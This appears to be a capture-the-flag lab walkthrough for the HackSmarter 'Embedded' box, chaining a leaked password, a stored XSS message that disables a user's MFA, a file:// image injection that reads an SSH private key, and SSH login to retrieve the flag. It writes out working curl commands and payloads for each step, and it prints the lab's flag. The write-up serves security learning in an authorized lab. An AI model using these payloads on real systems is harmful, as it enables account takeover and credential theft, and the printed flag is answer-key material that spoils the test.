# Embedded — Full Walkthrough

<div align="center">

<img src="assets/embedded-hero.png" alt="Embedded — HackSmarter Labs Web App to SSH CTF walkthrough" width="760"/>

**HackSmarter Labs · Web Application / Authentication / Sensitive File Disclosure / SSH · Medium**  
**Target:** `10.1.49.193` (`http://10.1.49.193:8080`)  
**Author:** [Sharat S Unnithan](https://github.com/SHARAT-S-UNNITHAN) · **Date:** 2026-12-23 UTC

[README](README.md) · [Answer](answers.txt) · [Evidence](evidence/)

</div>

---

## 🎯 Engagement Metadata

| Field | Value |
| :--- | :--- |
| **Engagement** | Embedded |
| **Platform** | HackSmarter Labs |
| **Platform Type** | Web Application / Authentication / Sensitive File Disclosure / SSH CTF (Medium) |
| **Target** | `10.1.49.193` |
| **OS / Stack** | Gunicorn / HackSmarter Cloud on :8080 · OpenSSH on :22 and :2222 |
| **Initial access** | Provisioned account `brian:HackSmarter123!` → `/dashboard` |
| **Author** | Sharat S Unnithan |
| **Date** | 2026-12-23 UTC |
| **GitHub** | `https://github.com/SHARAT-S-UNNITHAN/Embedded` |
| **Final flag** | `HSM{3xpL0iT_Ch41n_M4st3R}` |

---

## 📖 Box Summary

> Embedded is a simulated SaaS cloud-storage platform ("HackSmarter Cloud") running Gunicorn on port 8080, with two SSH daemons exposed on ports 22 and 2222. The client provides a standard account `brian:HackSmarter123!`, a leaked password `cJ2yxWMs3XEHbO` of unknown ownership, and a 501-entry `usernames.txt`.
>
> Testing the leaked password reveals it belongs to `tommy`, but tommy has TOTP MFA enabled and the login stops at `/mfa` with a pre-MFA session. The application's message composer accepts HTML, so a message sent to `tommy` containing a script that calls `/api/mfa/disable` executes in tommy's session context and disables their MFA. Logging in as `tommy` now reaches `/dashboard`, which exposes a report renderer (`POST /dashboard/report`) that resolves `file://` image sources into base64 data URIs. Supplying `<img src="file:///home/tommy/.ssh/id_rsa">` discloses tommy's OpenSSH private key. That key authenticates over SSH on port 2222 as `tommy`, and `/home/tommy/flag.txt` contains the final flag.

### Core Concepts Introduced in This Box

| Concept | Tool/Artifact | Significance |
| :--- | :--- | :--- |
| **Username/password testing** | `usernames.txt` + leaked password | Identifies `tommy` as the owner of the leaked password |
| **MFA gate** | `/mfa` + pre-MFA session | Blocks direct login even with valid credentials |
| **Stored XSS / authenticated CSRF** | Message body (`HTML supported`) → `fetch("/api/mfa/disable",{method:"POST",credentials:"include"})` | Performs state-changing action as tommy without their TOTP |
| **HTML local file disclosure** | `file://` image inside `report_html` | Reads arbitrary files readable by the web app user |
| **SSH key reuse** | `/home/tommy/.ssh/id_rsa` → `ssh -p 2222` | Direct shell as `tommy` |
| **Flag retrieval** | `/home/tommy/flag.txt` | `HSM{3xpL0iT_Ch41n_M4st3R}` |

---

## 📁 Repository Structure

| File/Folder | Description |
| :--- | :--- |
| `README.md` | Answer at a glance, attack path, screenshot gallery, private-artifact policy |
| `Guide.md` | Full detailed step-by-step walkthrough (this file) |
| `answers.txt` | Final flag with attack-chain summary |
| `Embedded_Walkthrough.txt` | Plain-text walkthrough notes |
| `assets/embedded-hero.png` | Hero banner |
| `assets/screenshots/` | 7 sanitized terminal-style screenshots |
| `evidence/` | 5 sanitized transcript files (recon, brian login, XSS MFA bypass, report file read, SSH flag) |
| `.gitignore` | Blocks private keys, cookies, raw captures and binaries |

> **Private artifacts not published:** tommy's SSH private key, raw HTTP response containing base64 key material, session cookies, raw console captures and the attacker VPN IP (`<ATTACKER_IP>`) remain outside this repository. See the "Private Artifacts Not Included — and Why" section in `README.md`.

---

## 🔍 Phase 1: Reconnaissance

**Target:** `10.1.49.193`

```bash
nmap -Pn -n -p 22,2222,8080 10.1.49.193
```

**Output (key ports):**

```text
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH 9.6p1 Ubuntu
2222/tcp open  EtherNetIP-1  OpenSSH 10.0p2 Debian
8080/tcp open  http-proxy    Gunicorn
```

`http://10.1.49.193:8080/` redirects `302` to `/login` and serves the **HackSmarter Cloud** application. Ports 80/443 are not exposed.

![Nmap scan of 10.1.49.193 showing ports 22, 2222, 8080 and Gunicorn redirect to /login](assets/screenshots/01-recon.png)

**Sanitized transcript:** [`evidence/recon_scope_redacted.txt`](evidence/recon_scope_redacted.txt)

---

## 👤 Phase 2: Initial Access as brian

The client provided a standard account:

- Username: `brian`
- Password: `HackSmarter123!`

```bash
curl -s -c bcookies.txt -D bh.txt -o bhome.html \
  -d 'username=brian&password=HackSmarter123!' \
  http://10.1.49.193:8080/login
```

**Response:**

```text
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: session=<REDACTED>; HttpOnly; Path=/
```

The dashboard (`Welcome back, brian`) links to `/messages`, `/messages/send`, `/update_profile`, `/mfa/setup` and `/logout`. The message composer at `/messages/send` takes a `recipient` and a `body` labelled **"Message Body (HTML supported)"**.

![Login as brian and enumerate dashboard and message composer links](assets/screenshots/02-brian-dashboard.png)

**Sanitized transcript:** [`evidence/brian_login_redacted.txt`](evidence/brian_login_redacted.txt)

---

## 🔑 Phase 3: Leaked Password and tommy's MFA Gate

The challenge supplied a 501-entry username list (`usernames.txt`) and a leaked password `cJ2yxWMs3XEHbO`. Testing the leaked password against `tommy` succeeds:

```bash
curl -s -c tcookies.txt -D - -o /dev/null \
  -d 'username=tommy&password=cJ2yxWMs3XEHbO' \
  http://10.1.49.193:8080/login
```

**Response:**

```text
HTTP/1.1 302 FOUND
Location: /mfa
```

The session cookie decodes to a pre-MFA session (`pre_mfa_user_id=2`) and does not grant dashboard access. `GET /mfa` asks for a 6-digit TOTP token, so the valid password alone is not enough.

---

## 🧪 Phase 4: Stored XSS Message Disables MFA

As `brian`, send `tommy` a message whose body is HTML/JavaScript:

```bash
BODY='<script>fetch("/api/mfa/disable",{method:"POST",credentials:"include"})</script>'
curl -s -b bcookies.txt -c bcookies.txt \
  --data-urlencode 'recipient=tommy' --data-urlencode "body=$BODY" \
  http://10.1.49.193:8080/messages/send
```

**Response:** `302 FOUND` → `/messages` ("Message sent!").

The message body is rendered as HTML in tommy's authenticated session context, causing the `fetch` to call `/api/mfa/disable` with tommy's cookies (`credentials: "include"`). After the message is rendered, retrying tommy's login returns `302 /dashboard` instead of `/mfa`:

```bash
curl -s -c tcookies.txt -D - -o /dev/null \
  -d 'username=tommy&password=cJ2yxWMs3XEHbO' \
  http://10.1.49.193:8080/login
# → Location: /dashboard
```

The tommy dashboard shows **Security Status: MFA is Disabled**.

![Leaked password valid for tommy requiring MFA; stored XSS disables MFA; tommy dashboard shows MFA is Disabled](assets/screenshots/03-xss-mfa-disable.png)

![tommy dashboard after MFA bypass showing MFA is Disabled and report link](assets/screenshots/04-tommy-dashboard.png)

**Sanitized transcript:** [`evidence/tommy_xss_mfa_bypass_redacted.txt`](evidence/tommy_xss_mfa_bypass_redacted.txt)

---

## 📄 Phase 5: Report Renderer Local File Disclosure

tommy's dashboard exposes `POST /dashboard/report` with field `report_html`. The renderer processes HTML and resolves `file://` image sources into embedded base64 data URIs.

Validation with `/etc/passwd`:

```bash
curl -s -b tcookies.txt \
  --data-urlencode 'report_html=<img src="file:///etc/passwd">' \
  http://10.1.49.193:8080/dashboard/report
```

Then request tommy's SSH private key:

```bash
curl -s -b tcookies.txt \
  --data-urlencode 'report_html=<img src="file:///home/tommy/.ssh/id_rsa">' \
  http://10.1.49.193:8080/dashboard/report -o report_resp.html
```

**Response:** `HTTP/1.1 200 OK`, `Content-Length: 5705`, containing a data URI:

```html
<img src="data:image/...;base64,<REDACTED KEY MATERIAL>">
```

Decoding the base64 payload produced 1,823 bytes beginning with `-----BEGIN OPENSSH PRIVATE KEY-----`. The key material is **not** published; save it privately as `key.raw` with mode `600`.

![Report file:// id_rsa render returns base64 data URI; key redacted; SSH on port 2222 succeeds as tommy](assets/screenshots/05-report-file-read.png)

**Sanitized transcript:** [`evidence/report_file_read_redacted.txt`](evidence/report_file_read_redacted.txt)

---

## 🖥️ Phase 6: SSH as tommy and Flag Retrieval

Connect to the secondary SSH service on port `2222` using the disclosed key:

```bash
chmod 600 key.raw
ssh -i key.raw -p 2222 -o StrictHostKeyChecking=no tommy@10.1.49.193
```

**Session:**

```text
$ id
uid=1000(tommy) gid=1000(tommy) groups=1000(tommy)

$ pwd
/home/tommy

$ ls -la
drwx------ 1 tommy tommy 4096 Jul 16 15:43 .ssh
-r-------- 1 tommy tommy   26 Jul 16 15:44 flag.txt

$ cat flag.txt
HSM{3xpL0iT_Ch41n_M4st3R}
```

![SSH shell as tommy reading /home/tommy/flag.txt with flag HSM{3xpL0iT_Ch41n_M4st3R}](assets/screenshots/06-ssh-flag.png)

**Sanitized transcript:** [`evidence/ssh_flag_redacted.txt`](evidence/ssh_flag_redacted.txt)

---

## 🏁 Phase 7: Final Answer

| Question | Answer | Source |
| :--- | :--- | :--- |
| What is the flag? | `HSM{3xpL0iT_Ch41n_M4st3R}` | `/home/tommy/flag.txt` over SSH on port `2222` |

![Embedded final flag summary](assets/screenshots/07-answers-summary.png)

> **Lab-artifact note:** No cleanup was performed during the live run and no cleanup verification is claimed. The sent message and disabled MFA state remain on the lab instance.

---

## 📦 Evidence Index

| Evidence file | What it shows |
| :--- | :--- |
| [`recon_scope_redacted.txt`](evidence/recon_scope_redacted.txt) | Open ports 22/2222/8080, Gunicorn redirect to `/login` |
| [`brian_login_redacted.txt`](evidence/brian_login_redacted.txt) | Provisioned login as brian, dashboard links, HTML message composer |
| [`tommy_xss_mfa_bypass_redacted.txt`](evidence/tommy_xss_mfa_bypass_redacted.txt) | Leaked password valid for tommy, `/mfa` gate, stored XSS `/api/mfa/disable`, MFA disabled |
| [`report_file_read_redacted.txt`](evidence/report_file_read_redacted.txt) | `POST /dashboard/report` `file://` read of tommy's `id_rsa` and SSH authentication on 2222 |
| [`ssh_flag_redacted.txt`](evidence/ssh_flag_redacted.txt) | SSH session as `tommy`, `flag.txt` read, final flag |

---

## 🔒 Private Artifacts Not Included — and Why

| Artifact | Why Not Published |
|---|---|
| Tommy's OpenSSH private key (`key.raw`) | Live credential material; publishes full SSH access to the target |
| Raw HTTP response containing the base64 key | Contains the same private key material |
| Session cookies / pre-MFA session values | Live session tokens; redacted in evidence |
| Raw console captures and raw screenshots | May contain session data or unrelated system detail |
| Attacker VPN IP / callback address | Infrastructure-specific; redacted as `<ATTACKER_IP>` |

**Why this is safe:** every private artifact is replaced by a sanitized transcript, the exact request/command used, and a description of what it demonstrated. Readers can reproduce the path in an authorized lab without the repository distributing live key material or session tokens.

> **Disclaimer:** This walkthrough is for authorized lab assessment and defensive learning only. Do not run these techniques against systems you do not own or have explicit written permission to test.

---

## 📚 References

- **Platform:** [HackSmarter Labs](https://www.hacksmarter.org/)
- **Web stack:** Gunicorn / HackSmarter Cloud (port 8080)
- **Vulnerability classes:** Stored XSS, authenticated API abuse, local file disclosure via HTML rendering
- **SSH:** OpenSSH on port 2222
- **Required answer:** [`answers.txt`](answers.txt)
- **Screenshots & overview:** [`README.md`](README.md)
